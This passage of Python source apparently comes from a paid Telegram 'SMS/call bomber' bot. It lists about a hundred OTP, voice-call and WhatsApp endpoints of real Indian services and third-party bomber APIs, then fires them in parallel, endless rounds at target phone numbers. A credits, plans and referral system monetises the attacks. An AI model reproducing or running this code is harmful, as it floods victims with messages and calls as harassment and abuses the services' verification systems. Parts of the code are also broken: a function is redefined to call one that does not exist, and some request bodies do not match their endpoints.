    {"name": "Pastebin", "url": "https://pastebin.com/raw/L75pSmyB", "method": "POST", "body": "{\"country_code\":\"+91\",\"phone\":\"{phone}\"}"},
    {"name": "OTP", "url": "https://pharmeasy.in/api/v2/auth/send-otp", "method": "POST", "body": "{\"country_code\":\"91\",\"phone_number\":\"{phone}\",\"persona_type\":\"STUDENT\",\"otp_type\":\"SHARED_DEFAULT\"}"},
    {"name": "OTP", "url": "https://pokerbaazi.com/v1/user/otplogin", "method": "POST", "body": "{\"feature\":\"\",\"phone\":\"+91{phone}\",\"type\":\"sms\",\"app_client_id\":\"null\"}"},
    {"name": "OTP", "url": "https://prod-backend.trinkerr.com/api/v1/web/traders/generateOtpForLogin", "method": "POST", "body": "{\"hash_key\":\"XfsoCeXADQA\",\"phone_number\":\"{phone}\"}"},
    {"name": "OTP", "url": "https://prod.myjar.app/v2/api/auth/sendOTP/call?phoneNumber={phone}", "method": "GET"},
    {"name": "OTP", "url": "https://production.apna.co/api/userprofile/v1/otp/", "method": "POST", "body": "{\"isPlaycircle\":false,\"mobile\":\"{phone}\",\"deviceId\":\"03aa8dc4-6f14-4ac1-aa16-f64fe5f250a1\",\"deviceName\":\"\",\"refCode\":\"\"}"},
    {"name": "Swiggy", "url": "https://profile.swiggy.com/api/v3/app/request_call_verification", "method": "POST", "body": "{\"isPlaycircle\":false,\"mobile\":\"{phone}\",\"deviceId\":\"6ebd671c-a5f7-4baa-904b-89d4f898ee79\",\"deviceName\":\"\",\"refCode\":\"\"}"},
    {"name": "Rapido", "url": "https://rapido.bike/api/v2/otp/generate", "method": "POST", "body": "{\"is_web\":\"3\",\"phone_number\":\"{phone}\"}"},
    {"name": "OTP", "url": "https://route.smytten.com/discover_user/NewDeviceDetails/addNewOtpCode", "method": "POST", "body": "{\"loginId\":\"+91{phone}\"}"},
    {"name": "OTP", "url": "https://rupaiyaraja.com/9987/src/api/otp.php?num={phone}", "method": "GET"},
    {"name": "OTP", "url": "https://rupeelending.com/apply-now/send-otp", "method": "POST", "body": "{\"method\":\"call\",\"phone\":\"+91{phone}\",\"language\":\"en-IN\",\"grantType\":\"retry\"}"},
    {"name": "Salarytopup", "url": "https://salarytopup.in/api/Api/Website/InstantJourneyController/appCustomerRegisteration", "method": "POST", "body": "{\"mobile\":\"{phone}\",\"event_name\":\"login\"}"},
    {"name": "ConfirmTKT", "url": "https://securedapi.confirmtkt.com/api/platform/register?newOtp=true&mobileNumber={phone}", "method": "GET"},
    {"name": "Services", "url": "https://services.mxgrability.rappi.com/api/rappi-authentication/login/whatsapp/create", "method": "POST", "body": "{\"mobile\":\"{phone}\",\"platform\":\"Android\",\"mode\":\"new_user\",\"channel\":\"whatsapp\"}"},
    {"name": "OTP", "url": "https://sr-wave-api.shiprocket.in/v1/customer/auth/otp/send", "method": "POST", "body": "{\"mobile\":\"{phone}\",\"type\":\"voice\"}"},
    {"name": "OTP", "url": "https://stratzy.in/api/web/auth/sendPhoneOTP", "method": "POST", "body": "{\"mobile\":\"{phone}\",\"whatsapp_opt_in\":1}"},
    {"name": "OTP", "url": "https://stratzy.in/api/web/whatsapp/sendOTP", "method": "POST", "body": "{\"mobile\":\"{phone}\"}"},
    {"name": "T", "url": "https://t.me/+-4r50F3ip94zMmE1", "method": "POST", "body": "{\"mobileNo\":\"{phone}\",\"countryCode\":\"+91\",\"appCode\":\"un\"}"},
    {"name": "Unacademy", "url": "https://unacademy.com/api/v1/user/get_app_link/", "method": "POST", "body": "{\"mobileNo\":\"{phone}\"}"},
    {"name": "Unacademy", "url": "https://unacademy.com/api/v3/user/user_check/?enable-email=true", "method": "POST", "body": "{\"mobileNumber\":\"{phone}\",\"deviceOS\":\"Web\",\"applSource\":\"PL\"}"},
    {"name": "OTP", "url": "https://wakefit.co/api/v3/user/otp", "method": "POST", "body": "{\"mobileNumber\":\"{phone}\",\"isNew\":1}"},
    {"name": "Loans", "url": "https://webapi.loanzap.in/v2/apply-loan/register-user", "method": "POST", "body": "{\"mobileNumber\":\"{phone}\",\"otpType\":\"VOICE\"}"},
    {"name": "OTP", "url": "https://webapi.mobikwik.com/p/account/otp/cell/v2", "method": "POST", "body": "{\"mobileNumber\":\"{phone}\"}"},
    {"name": "1mg", "url": "https://www.1mg.com/auth_api/v6/create_token", "method": "POST", "body": "{\"mobile_number\":\"{phone}\",\"method\":\"call\",\"uid\":\"12692588\"}"},
    {"name": "OTP", "url": "https://www.airtel.in/thanks-app/otp", "method": "POST", "body": "{\"mobile_number\":\"{phone}\",\"type\":\"voice\"}"},
    {"name": "AJIO", "url": "https://www.ajio.com/api/auth/send-otp", "method": "POST", "body": "{\"mobile_number\":\"{phone}\"}"},
    {"name": "OTP", "url": "https://www.apollo247.com/api/v2/otp/send", "method": "POST", "body": "{\"name\":\"Binod\",\"mobile\":\"{phone}\",\"email\":\"test@gmail.com\",\"terms\":\"1\"}"},
    {"name": "OTP", "url": "https://www.bajajfinserv.in/api/v1/otp/generate", "method": "POST", "body": "{\"new_user\":true,\"mobile_no\":\"{phone}\"}"},
    {"name": "OTP", "url": "https://www.bigbasket.com/bb-oauth/api/v2.0/otp/generate/", "method": "POST", "body": "{\"number\":\"{phone}\",\"otpOnCall\":true}"},
    {"name": "OTP", "url": "https://www.bigbasket.com/bb-oauth/api/v3.0/voice-otp/", "method": "POST", "body": "{\"number\":\"{phone}\",\"otp_on_call\":true}"},
    {"name": "OTP", "url": "https://www.careers360.com/ajax/no-cache/user/otp-send", "method": "POST", "body": "{\"number\":\"{phone}\"}"},
    {"name": "Cashify", "url": "https://www.cashify.in/api/cu01/v1/app-link?mn={phone}", "method": "GET"},
    {"name": "OTP", "url": "https://www.cult.fit/api/auth/loginPhoneSendOtp", "method": "POST", "body": "{\"otpOnCall\":true,\"otpType\":8,\"mobile\":\"{phone}\"}"},
    {"name": "OTP", "url": "https://www.dmart.in/api/v1/otp/send", "method": "POST", "body": "{\"pan\":\"ABCDE1234F\",\"name\":\"Binod\",\"mobile\":\"{phone}\",\"email\":\"test@gmail.com\",\"terms\":\"1\"}"},
    {"name": "OTP", "url": "https://www.docsapp.com/api/otp", "method": "POST", "body": "{\"payload\":{\"allowWhatsapp\":true,\"mobile\":\"+91{phone}\"},\"type\":\"mobile\"}"},
    {"name": "OTP", "url": "https://www.firstcry.com/api/sendotp", "method": "POST", "body": "{\"phone\":\"+91{phone}\",\"channel\":\"whatsapp\"}"},
    {"name": "Flipkart", "url": "https://www.flipkart.com", "method": "POST", "body": "{\"phone\":\"+91{phone}\",\"recaptcha_response\":\"dummy_token\"}"},
    {"name": "Flipkart", "url": "https://www.flipkart.com/api/5/user/otp/generate", "method": "POST", "body": "{\"phone\":\"+91{phone}\"}"},
    {"name": "Flipkart", "url": "https://www.flipkart.com/api/6/user/voice-otp/generate", "method": "POST", "body": "{\"phone\":\"{phone}\",\"app_signature\":\"4pFtQJwcz6y\"}"},
    {"name": "OTP", "url": "https://www.foxy.in/api/v2/users/send_otp", "method": "POST", "body": "{\"phone\":\"{phone}\",\"app_signature\":\"wk+avHrHZf2\"}"},
    {"name": "OTP", "url": "https://www.freecharge.in/api/otp", "method": "POST", "body": "{\"phone\":\"{phone}\",\"countryCallingCode\":\"+91\"}"},
    {"name": "Goibibo", "url": "https://www.goibibo.com/api/otp", "method": "POST", "body": "{\"phone\":\"{phone}\",\"countryCode\":\"+91\",\"ip\":\"152.58.58.64\"}"},
    {"name": "Goibibo", "url": "https://www.goibibo.com/user/voice-otp/generate/", "method": "POST", "body": "{\"phone\":\"{phone}\",\"countryCode\":\"91\"}"},
    {"name": "Gopinkcabs", "url": "https://www.gopinkcabs.com/app/cab/customer/login_admin_code.php", "method": "POST", "body": "{\"phone\":\"{phone}\",\"country_code\":\"+91\",\"nod\":4}"},
    {"name": "OTP", "url": "https://www.happyeasygo.com/heg_api/user/sendRegisterOTP.do?phone=91%20{phone}", "method": "GET"},
    {"name": "OTP", "url": "https://www.healthifyme.com/api/otp", "method": "POST", "body": "{\"phone\":\"{phone}\",\"email\":\"sdhabai09@gmail.com\"}"},
    {"name": "OTP", "url": "https://www.irctc.co.in/api/otp", "method": "POST", "body": "{\"phone\":\"{phone}\",\"guid\":\"2952fa812660c58dc160ca6c9894221d\"}"},
    {"name": "OTP", "url": "https://www.jio.com/api/otp", "method": "POST", "body": "{\"phone\":\"{phone}\",\"isOtpViaCallAtLogin\":\"true\"}"},
    {"name": "OTP", "url": "https://www.jiomart.com/api/v1/auth/otp/send", "method": "POST", "body": "{\"phone\":\"{phone}\",\"loginData\":\"LOGIN_USING_PHONE\"}"},
    {"name": "OTP", "url": "https://www.jockey.in/apps/jotp/api/login/resend-otp/+91{phone}?whatsapp=true", "method": "GET"},
    {"name": "Lybrate", "url": "https://www.lybrate.com/w-api/surgery/lead/submit", "method": "POST", "body": "{\"phone\":\"{phone}\",\"terms\":true,\"whatsapp\":true}"},
    {"name": "OTP", "url": "https://www.makaan.com/apis/nc/sendOtpOnCall/16257065/{phone}?callType=otpOnCall", "method": "GET"},
    {"name": "MakeMyTrip", "url": "https://www.makemytrip.com/api/4/voice-otp/generate", "method": "POST", "body": "{\"phone\":\"{phone}\",\"voice\":true}"},
    {"name": "MakeMyTrip", "url": "https://www.makemytrip.com/api/umbrella/otp", "method": "POST", "body": "{\"phone\":\"{phone}\"}"},
    {"name": "Meesho", "url": "https://www.meesho.com/api/v1/user/login/request-otp", "method": "POST", "body": "{\"phoneCode\":\"+91\",\"telephone\":\"{phone}\"}"},
    {"name": "OTP", "url": "https://www.mfine.com/api/otp", "method": "POST", "body": "{\"phoneNo\":\"{phone}\",\"journey_down\":\"true\"}"},
    {"name": "OTP", "url": "https://www.mobikwik.com/otp", "method": "POST", "body": "{\"phoneNo\":\"{phone}\"}"},
    {"name": "Muscleblaze", "url": "https://www.muscleblaze.com/veronica/user/validate/whatsapp/9/{phone}/signup?plt=2&st=9", "method": "GET"},
    {"name": "Muthootfinance", "url": "https://www.muthootfinance.com/smsapi.php", "method": "POST", "body": "{\"phoneNumber\":\"+91{phone}\",\"email\":\"test@gmail.com\",\"occupationTypeId\":\"7\",\"monthlySalary\":\"52800\",\"panCard\":\"TSISV5434B\",\"brandId\":\"4dd2f611-32b6-42a4-a14b-d493dc885000\"}"},
    {"name": "OTP", "url": "https://www.my11circle.com/api/fl/auth/v3/getOtp", "method": "POST", "body": "{\"phoneNumber\":\"+91{phone}\",\"email\":\"test@gmail.com\",\"occupationTypeId\":\"7\",\"monthlySalary\":\"537078\",\"panCard\":\"GSISB5468H\",\"brandId\":\"d7c6bc00-9517-4d20-86f7-78b07f18a46d\"}"},
    {"name": "Myntra", "url": "https://www.myntra.com/gw/mobile-auth/otp/generate", "method": "POST", "body": "{\"phoneNumber\":\"+91{phone}\",\"email\":\"test@gmail.com\",\"occupationTypeId\":\"7\",\"monthlySalary\":\"538355\",\"panCard\":\"FUOUR2389B\",\"brandId\":\"165a2d32-d1bd-4287-b2db-104a7feee308\"}"},
    {"name": "Myntra", "url": "https://www.myntra.com/gw/mobile-auth/voice-otp", "method": "POST", "body": "{\"phoneNumber\":\"+91{phone}\",\"email\":\"test@gmail.com\",\"occupationTypeId\":\"7\",\"monthlySalary\":\"546481\",\"panCard\":\"GDODJ5434B\",\"brandId\":\"676027d3-a43c-4716-9663-7272f5df1ac7\",\"domain\":\"app.fastsalary.com\"}"},
    {"name": "OTP", "url": "https://www.myvi.in/otp", "method": "POST", "body": "{\"phoneNumber\":\"+91{phone}\",\"email\":\"test@gmail.com\",\"occupationTypeId\":\"7\",\"monthlySalary\":\"55000\",\"panCard\":\"ABCDE5438F\",\"brandId\":\"0dbae4da-461a-4959-aa82-6a788de61593\"}"},
    {"name": "OTP", "url": "https://www.netmeds.com/api/send_otp", "method": "POST", "body": "{\"phoneNumber\":\"+91{phone}\",\"email\":\"test@gmail.com\",\"occupationTypeId\":\"7\",\"monthlySalary\":\"65000\",\"panCard\":\"VUJVU5675H\",\"brandId\":\"4b2f828d-e7d4-45d2-be7d-f2a0ee6a70ae\"}"},
    {"name": "Netmeds", "url": "https://www.netmeds.com/mst/rest/v1/id/details/{phone}", "method": "GET"},
    {"name": "OTP", "url": "https://www.nobroker.in/api/v3/account/otp/send", "method": "POST", "body": "{\"phoneNumber\":\"{phone}\"}"},
    {"name": "Nykaa", "url": "https://www.nykaa.com/app-api/index.php/customer/send_otp", "method": "POST", "body": "{\"phone_number\":\"{phone}\",\"country_code\":\"91\",\"platform\":\"web\"}"},
    {"name": "Olx", "url": "https://www.olx.in/api/auth/authenticate?lang=en-IN", "method": "POST", "body": "{\"phone_number\":\"{phone}\"}"},
    {"name": "OTP", "url": "https://www.oyorooms.com/api/pwa/generateotp?locale=en", "method": "POST", "body": "{\"phone_number\":{\"number\":\"{phone}\",\"country_code\":\"+91\"}}"},
    {"name": "PhonePe", "url": "https://www.phonepe.com/api/v2/otp", "method": "POST", "body": "{\"rmn\":\"{phone}\",\"purpose\":\"REGISTRATION\"}"},
    {"name": "OTP", "url": "https://www.portea.com/api/otp", "method": "POST", "body": "{\"siteId\":\"1\",\"mobileNum\":\"{phone}\",\"appType\":\"androidfull\"}"},
    {"name": "OTP", "url": "https://www.practo.com/api/v2/send-otp", "method": "POST", "body": "{\"user\":{\"phone_number\":\"+91{phone}\"},\"via\":\"whatsapp\"}"},
    {"name": "OTP", "url": "https://www.pristyncare.com/api/otp", "method": "POST", "body": "{\"user_id\":\"{phone}\"}"},
    {"name": "Proptiger", "url": "https://www.proptiger.com/madrox/app/v2/entity/login-with-number-on-call", "method": "POST", "body": "{\"user_phone\":\"{phone}\"}"},
    {"name": "Realestateindia", "url": "https://www.realestateindia.com/mobile-script/indian_mobile_verification_form.php", "method": "POST", "body": "{\"username\":\"{phone}\"}"},
    {"name": "Realestateindia", "url": "https://www.realestateindia.com/mobile-script/indian_mobile_verification_form.php?sid=0.5983221395805354", "method": "POST", "body": "{\"actionRequestContext\":{\"loginId\":\"{phone}\",\"loginType\":\"MOBILE\",\"verificationType\":\"OTP\",\"type\":\"LOGIN_IDENTITY_VERIFY\"}}"},
    {"name": "Realestateindia", "url": "https://www.realestateindia.com/thanks.php?newreg", "method": "POST", "body": "{\"cell\":\"{phone}\"}"},
    {"name": "OTP", "url": "https://www.reliancedigital.in/api/otp", "method": "POST", "body": "{\"channelPartnerID\":\"MSMIND\",\"mobileNumber\":\"{phone}\",\"country\":\"IN\",\"timestamp\":\"{timestamp}\"}"},
    {"name": "OTP", "url": "https://www.rummycircle.com/api/fl/account/v1/sendOtp", "method": "POST", "body": "{\"city\":\"Mumbai\",\"firstName\":\"Uiop Kumar\",\"mobile\":\"{phone}\",\"disease\":\"Hair Loss\",\"source\":\"lybrate_seo\",\"pageType\":\"Home Page\",\"additionalParams\":{\"referralUrl\":\"https://www.lybrate.com/\",\"uid\":null,\"lpt\":\"lybrate_seo\"},\"checkedSymptoms\":[]}"},
    {"name": "OTP", "url": "https://www.rummycircle.com/api/fl/auth/v3/getOtp", "method": "POST", "body": "{\"city\":362,\"phone\":\"{phone}\",\"source\":\"myaccount\"}"},
    {"name": "OTP", "url": "https://www.samsung.com/in/api/v1/sso/otp/init", "method": "POST", "body": "{\"contact\":\"{phone}\"}"},
    {"name": "OTP", "url": "https://www.shemaroome.com/users/resend_otp", "method": "POST", "body": "{\"contactNumber\":\"{phone}\",\"domainId\":\"2\"}"},
    {"name": "Shopsy", "url": "https://www.shopsy.in/1.rome/api/1/action/view", "method": "POST", "body": "{\"country_code\":\"+91\",\"phone\":\"{phone}\"}"},
    {"name": "Snapdeal", "url": "https://www.snapdeal.com/authenticate", "method": "POST", "body": "{\"country_code\":\"91\",\"phone_number\":\"{phone}\",\"persona_type\":\"STUDENT\",\"otp_type\":\"SHARED_DEFAULT\"}"},
    {"name": "Swiggy", "url": "https://www.swiggy.com/mapi/auth/sms-otp", "method": "POST", "body": "{\"feature\":\"\",\"phone\":\"+91{phone}\",\"type\":\"sms\",\"app_client_id\":\"null\"}"},
    {"name": "Tata Capital", "url": "https://www.tataneu.com/api/auth/send-otp", "method": "POST", "body": "{\"hash_key\":\"XfsoCeXADQA\",\"phone_number\":\"{phone}\"}"},
    {"name": "OTP", "url": "https://www.toppr.com/api/otp", "method": "POST", "body": "{\"hash_type\":\"original\",\"phone_number\":\"91{phone}\",\"request_id\":\"{timestamp}\",\"retries\":0}"},
    {"name": "OTP", "url": "https://www.vedantu.com/api/otp", "method": "POST", "body": "{\"isPlaycircle\":false,\"mobile\":\"{phone}\",\"deviceId\":\"03aa8dc4-6f14-4ac1-aa16-f64fe5f250a1\",\"deviceName\":\"\",\"refCode\":\"\"}"},
    {"name": "OTP", "url": "https://www.whitehatjr.com/api/otp", "method": "POST", "body": "{\"isPlaycircle\":false,\"mobile\":\"{phone}\",\"deviceId\":\"6ebd671c-a5f7-4baa-904b-89d4f898ee79\",\"deviceName\":\"\",\"refCode\":\"\"}"},
    {"name": "Zomato", "url": "https://www.zomato.com/php/asyncLogin.php", "method": "POST", "body": "{\"is_web\":\"3\",\"phone_number\":\"{phone}\"}"},
    {"name": "Zomato", "url": "https://www.zomato.com/php/o2_api_handler.php", "method": "POST", "body": "{\"loginId\":\"+91{phone}\"}"},
    {"name": "Zomato", "url": "https://www.zomato.com/webroutes/auth/login", "method": "POST", "body": "{\"loginId\":\"{phone}\",\"type\":\"MOBILE\",\"countryCode\":\"91\"}"},
    {"name": "Lybrate", "url": "https://www.lybrate.com/", "method": "POST", "body": "{\"method\":\"call\",\"phone\":\"+91{phone}\",\"language\":\"en-IN\",\"grantType\":\"retry\"}"},
    {"name": "Bomber", "url": "http://sms-bomber.subhxcosmo.workers.dev/api?num={phone}", "method": "GET"},
    {"name": "Bomber", "url": "https://atomic-bomber.cyclic.app/bomb?num={phone}", "method": "GET"},
    {"name": "Bolbet-liart", "url": "https://bolbet-liart.vercel.app/?key=roots&number={phone}", "method": "GET"},
    {"name": "Bomber", "url": "https://bombar-1.vercel.app/api/bom?number={phone}", "method": "GET"},
    {"name": "Bomber", "url": "https://bombar-api-2.vercel.app/all?number={phone}", "method": "GET"},
    {"name": "Bomber", "url": "https://bomber-apis-9ekv.onrender.com/bom?key=felix&num={phone}", "method": "GET"},
    {"name": "Bomber", "url": "https://bomber-by-mahadev.paskhinpf9.workers.dev/?phone={phone}", "method": "GET"},
    {"name": "Bomber", "url": "https://bomber-part-1.onrender.com/bomb?phone={phone}&key=admin123&cycles=3", "method": "GET"},
    {"name": "Bomber", "url": "https://bomber-pro.onrender.com/bomb?phone={phone}&key=shuvo&cycles=5", "method": "GET"},
    {"name": "Bomber", "url": "https://bomber-tools.xyz/?mobile={phone}&accesskey=bombersmm&submit=Submit", "method": "GET"},
    {"name": "Bomber", "url": "https://bomber-update-default-rtdb.firebaseio.com/devices/", "method": "POST", "body": "{\"mobileNumber\":\"{phone}\",\"otpType\":\"VOICE\"}"},
    {"name": "Bomber", "url": "https://bomberr.onrender.com/num={phone}", "method": "GET"},
    {"name": "Bomber", "url": "https://bomberrr.vercel.app/?key=roots&number={phone}", "method": "GET"},
    {"name": "Bomber", "url": "https://brutal-bomber-part-2.onrender.com/bomb?phone={phone}&key=admin123&cycles=3", "method": "GET"},
    {"name": "Bomber", "url": "https://call-bomber-50k3t8a6r-rohit-harshes-projects.vercel.app/bomb?number={phone}", "method": "GET"},
    {"name": "Bomber", "url": "https://call-bomber-50k3t8a6r.vercel.app/bomb?number={phone}", "method": "GET"},
    {"name": "Bomber", "url": "https://freefire-api.ct.ws/bomber4.php?phone={phone}&duration=10", "method": "GET"},
    {"name": "Bomber", "url": "https://fury-bomber.vercel.app/api/bomb?number={phone}", "method": "GET"},
    {"name": "Bomber", "url": "https://mega-bomber.onrender.com/api?phone={phone}", "method": "GET"},
    {"name": "Bomber", "url": "https://nuclear-bomber.herokuapp.com/api?phone={phone}", "method": "GET"},
    {"name": "Bomber", "url": "https://splexxo1-2api.vercel.app/bomb?phone={phone}&key=SPLEXXO", "method": "GET"},
    {"name": "Bomber", "url": "https://thakur-bombcyber.kundanjha7782.workers.dev/?mobile={phone}", "method": "GET"},
    {"name": "Bomber", "url": "https://ultimate-bomber.vercel.app/api/bomb?number={phone}", "method": "GET"},
    {"name": "Bomber", "url": "https://ultra-brutal-bomber.onrender.com/bomb?phone={phone}&key=admin123&cycles=3", "method": "GET"},
]

JOBS = {}
JOB_LOCK = threading.Lock()


def clean_phone(raw):
    d = re.sub(r"\D", "", raw or "")
    if d.startswith("91") and len(d) == 12:
        d = d[2:]
    if d.startswith("0") and len(d) == 11:
        d = d[1:]
    return d if len(d) == 10 else ""


def build_req(api, phone):
    url = api["url"].replace("{phone}", phone)
    method = api.get("method", "POST")
    headers = {"User-Agent": UA, "Accept": "application/json, text/plain, */*",
               "Accept-Language": "en-IN,en;q=0.9"}
    data = None
    if method == "POST":
        raw = (api.get("body") or '{"phone":"{phone}"}').replace("{phone}", phone)
        raw = raw.replace("{timestamp}", str(int(time.time() * 1000)))
        data = raw.encode()
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    return req


_DEAD = set()
_DEAD_LOCK = threading.Lock()
_STATS = {"ok": 0, "fail": 0, "dead": 0}
_STATS_LOCK = threading.Lock()

# Jin-ko apna alag threading/global state chahiye hi nahi – sab stateless


def build_req(api, phone):
    return _build_req(api, phone)


def fire(api, phone):
    """Single API call. Returns (ok, kind) ; kind in ok/fail/dead/stop"""
    key = api["url"]
    with _DEAD_LOCK:
        if key in _DEAD:
            return False, "dead"
    try:
        req = build_req(api, phone)
        with urllib.request.urlopen(req, timeout=8) as r:
            body = r.read(300)
            st = getattr(r, "status", 200)
            if st not in (200, 201, 202, 204):
                return False, "fail"
            low = body.lower()
            ok = not (b"error" in low and b"success" not in low)
            return ok, ("ok" if ok else "fail")
    except Exception as e:
        code = getattr(e, "code", None)
        if code in (404, 410, 400, 405, 422, 429, 500, 502, 503):
            # 429/500 = rate limit/load, dead nahi – sirf fail
            if code in (404, 410, 405, 422):
                with _DEAD_LOCK:
                    _DEAD.add(key)
                    _STATS["dead"] += 1
        return False, "fail"


def _cycle(phone, pool):
    """Ek poora batch: apni pool ke saare APIs ek round, parallel."""
    batch = [a for a in pool]
    random.shuffle(batch)
    ok = 0
    dead = 0
    with ThreadPoolExecutor(max_workers=max(4, min(BATCH_POOL, len(batch)))) as ex:
        futs = [ex.submit(fire, a, phone) for a in batch]
        for f in futs:
            try:
                o, k = f.result()
                if o:
                    ok += 1
                if k == "dead":
                    dead += 1
            except Exception:
                pass
    return ok, len(batch) - ok, dead


def _runner(jid):
    """Continuous runner: jab tak user STOP na kare, har number, har round."""
    job = JOBS.get(jid)
    if not job:
        return
    numbers = job["numbers"]
    n = len(numbers)
    rounds_total = job["rounds"]          # 0 = infinite
    done_rounds = 0
    pool = APIS or APIS_FALLBACK
    try:
        while not job["stop"]:
            if rounds_total and done_rounds >= rounds_total:
                break
            # credits: infinite mode me har round ka charge pehle
            if rounds_total == 0 and not job["free"]:
                _u = get_user(job["uid"])
                bal = (_u["credits"] if _u else 0)
                if bal < CREDITS_PER_ROUND:
                    job["note"] = "credits over"
                    break
                take_credits(job["uid"], CREDITS_PER_ROUND)
            # har number pe round, parallel batch-inside number
            for ph in numbers:
                if job["stop"]:
                    break
                o, f, d = _cycle(ph, pool)
                with JOB_LOCK:
                    job["hits"] += o + f
                    job["ok"] += o
                    job["fail"] += f
                    job["per"][ph] = job["per"].get(ph, 0) + o
                with _STATS_LOCK:
                    _STATS["ok"] += o
                    _STATS["fail"] += f
                # dead APIs hata lo ek baar (agar list me ho to)
                if d and len(pool) > 8:
                    with _DEAD_LOCK:
                        dead_now = set(_DEAD)
                    if dead_now:
                        pool = [a for a in pool if a["url"] not in dead_now] or (APIS or APIS_FALLBACK)
                time.sleep(BATCH_DELAY)
            done_rounds += 1
            with JOB_LOCK:
                job["rounds_done"] = done_rounds
            run("UPDATE jobs SET hits=?,ok=?,fail=? WHERE id=?",
                (job["hits"], job["ok"], job["fail"], jid))
            if BATCH_DELAY:
                time.sleep(BATCH_DELAY)
    except Exception as e:
        job["note"] = "crash: %s" % e
    finally:
        job["status"] = "stopped" if job["stop"] else "done"
        run("UPDATE jobs SET status=?,ended=? WHERE id=?", (job["status"], NOW(), jid))
        run("UPDATE users SET hits=hits+? WHERE uid=?", (job["ok"], job["uid"]))
        note = job.get("note") or ("stop kiya" if job["stop"] else "rounds poore")
        body = (f"✅ <b>{t('job khatam')}</b>\n" + q(
            f"📱 <b>{len(numbers)}</b> {t('numbers')}\n"
            f"🔁 {t('rounds')}: <b>{done_rounds if done_rounds else '-'}</b>"
            f"{' (∞)' if rounds_total == 0 else ''}\n"
            f"🔥 {t('sent')}: <b>{num(job['hits'])}</b>\n"
            f"✅ {t('delivered')}: {num(job['ok'])}\n❌ {t('failed')}: {num(job['fail'])}\n"
            f"🎯 {t('job id')}: <code>{jid}</code>\n"
            f"📌 {note}"))
        notify(job["uid"], body)


def new_job(uid, numbers, rounds, workers=24, free=False):
    jid = f"J{int(time.time())}{random.randint(100, 999)}"
    job = {"id": jid, "uid": uid, "numbers": numbers, "phone": numbers[0],
           "rounds": rounds, "rounds_done": 0, "hits": 0, "ok": 0, "fail": 0,
           "per": {}, "workers": workers, "status": "running", "stop": False,
           "free": free, "started": time.time(), "note": ""}
    with JOB_LOCK:
        JOBS[jid] = job
    run("INSERT INTO jobs(id,uid,phone,rounds,hits,ok,fail,status,workers,started) "
        "VALUES(?,?,?,?,0,0,0,'running',?,?)",
        (jid, uid, ",".join(numbers)[:480], rounds, workers, NOW()))
    threading.Thread(target=_runner, args=(jid,), daemon=True).start()
    return jid


def parse_phones(txt):
    """Ek message me kai numbers: comma, space, newline, +91, 0, dash sab chalega.
    Returns (list, bad_list)"""
    raw = re.split(r"[\s,;/|]+", (txt or "").strip())
    out, bad, seen = [], [], set()
    for tok in raw:
        if not tok:
            continue
        digits = re.sub(r"\D", "", tok)
        if not digits:
            continue
        ph = clean_phone(digits)
        if ph and ph not in seen:
            seen.add(ph)
            out.append(ph)
        elif not ph and len(digits) >= 6:
            bad.append(tok)
    return out[:MAX_NUMBERS], bad


def live_jobs():
    with JOB_LOCK:
        return [j for j in JOBS.values() if j["status"] == "running"]

# ══════════════════════════════════════════════════════════════════
#  CARDS
# ══════════════════════════════════════════════════════════════════
def kb_home(uid):
    rows = [
        [B("💥 ʙᴏᴍʙ sᴛᴀʀᴛ", "home:bomb", style="success")],
        [B("🔴 ꜱᴛᴏᴘ ᴀʟʟ", "home:stop", style="danger"), B("📊 ᴀᴄᴛɪᴠᴇ", "home:active")],
        [B("⚡ ᴄʀᴇᴅɪᴛꜱ", "home:credits", style="primary"), B("🛒 ᴘʟᴀɴꜱ", "home:plans")],
        [B("👥 ɪɴᴠɪᴛᴇ (+6)", "home:invite"), B("📖 ʜᴇʟᴘ", "home:help")],
    ]
    if is_admin(uid):
        rows.append([B("🛡 ᴀᴅᴍɪɴ ᴘᴀɴᴇʟ", "adm:home", style="danger")])
    return kb(*rows)


def card_home(uid, first=False):
    u = get_user(uid) or {"credits": 0, "hits": 0, "refs": 0}
    title = ("⚡ <b>ᴊᴇxxʏ ɴᴏɪʀ ʙᴏᴍʙᴇʀ</b>\n" if not first else "🌑 <b>ʙᴏᴏᴛ ᴏɴʟɪɴᴇ</b>\n")
    body = q(
        f"<b>{t('namaste')} {name_of(uid)}</b> 👋\n"
        f"⚡ {t('credits')}: <b>{num(u['credits'])}</b>  ·  💥 {t('hits')}: <b>{num(u['hits'])}</b>\n"
        f"👥 {t('invites')}: <b>{u['refs']}</b>\n\n"
        f"🧠 <b>{len(APIS) if APIS else 0} endpoints</b> · {t('single phone = 1 credit')}\n"
        f"💬 {t('credits khatam')}? — 👥 {t('invite se')} +{REF_BONUS} {t('free')} {t('ya')} /plans"
    )
    mark = kb(
        [B("💥 ʙᴏᴍʙ sᴛᴀʀᴛ", "home:bomb", style="success")],
        [B("🔴 ꜱᴛᴏᴘ ᴀʟʟ", "home:stop", style="danger"), B("📊 ᴀᴄᴛɪᴠᴇ", "home:active")],
        [B("⚡ ᴄʀᴇᴅɪᴛꜱ", "home:credits", style="primary"), B("🛒 ᴘʟᴀɴꜱ", "home:plans")],
        [B("👥 ɪɴᴠɪᴛᴇ (+6)", "home:invite"), B("📖 ʜᴇʟᴘ", "home:help")],
        [B("🛡 ᴀᴅᴍɪɴ ᴘᴀɴᴇʟ", "adm:home", style="danger")] if is_admin(uid) else
        [B("💬 ᴄᴏɴᴛᴀᴄᴛ ᴏᴡɴᴇʀ", url=f"https://t.me/{OWNER_TAG[1:]}", style="primary")],
    )
    if first:
        title += f"<i>{t('poora arsenal')} — {len(APIS)} APIs {t('load ho gaye')}</i>\n━━━━━━━━━━━━━━━\n"
    return title + body if False else title + body, mark


def send_home(cid, uid, first=False):
    txt, mark = card_home(uid, first)
    send(cid, txt, mark)


def card_credits(uid):
    u = get_user(uid)
    body = q(
        f"⚡ <b>{num(u['credits'])}</b> {t('credits bache')}\n\n"
        f"💥 {t('per round (sab numbers)')} — {CREDITS_PER_ROUND} {t('credit')}\n"
        f"♾ {t('rounds na do to /stop tak chalta hai')}\n"
        f"📉 {t('total spent')}: {num(u['spent'])}  ·  💥 {t('hits')}: {num(u['hits'])}\n\n"
        f"👥 {t('har invite par')} +{REF_BONUS} {t('credits')}"
    )
    return head("ᴄʀᴇᴅɪᴛꜱ") + body, kb(
        [B("🛒 ʙᴜʏ ᴄʀᴇᴅɪᴛꜱ", "plan:menu", style="success")],
        [B("👥 ɪɴᴠɪᴛᴇ ɢᴇᴛ +6 ꜰʀᴇᴇ", "home:invite", style="primary")],
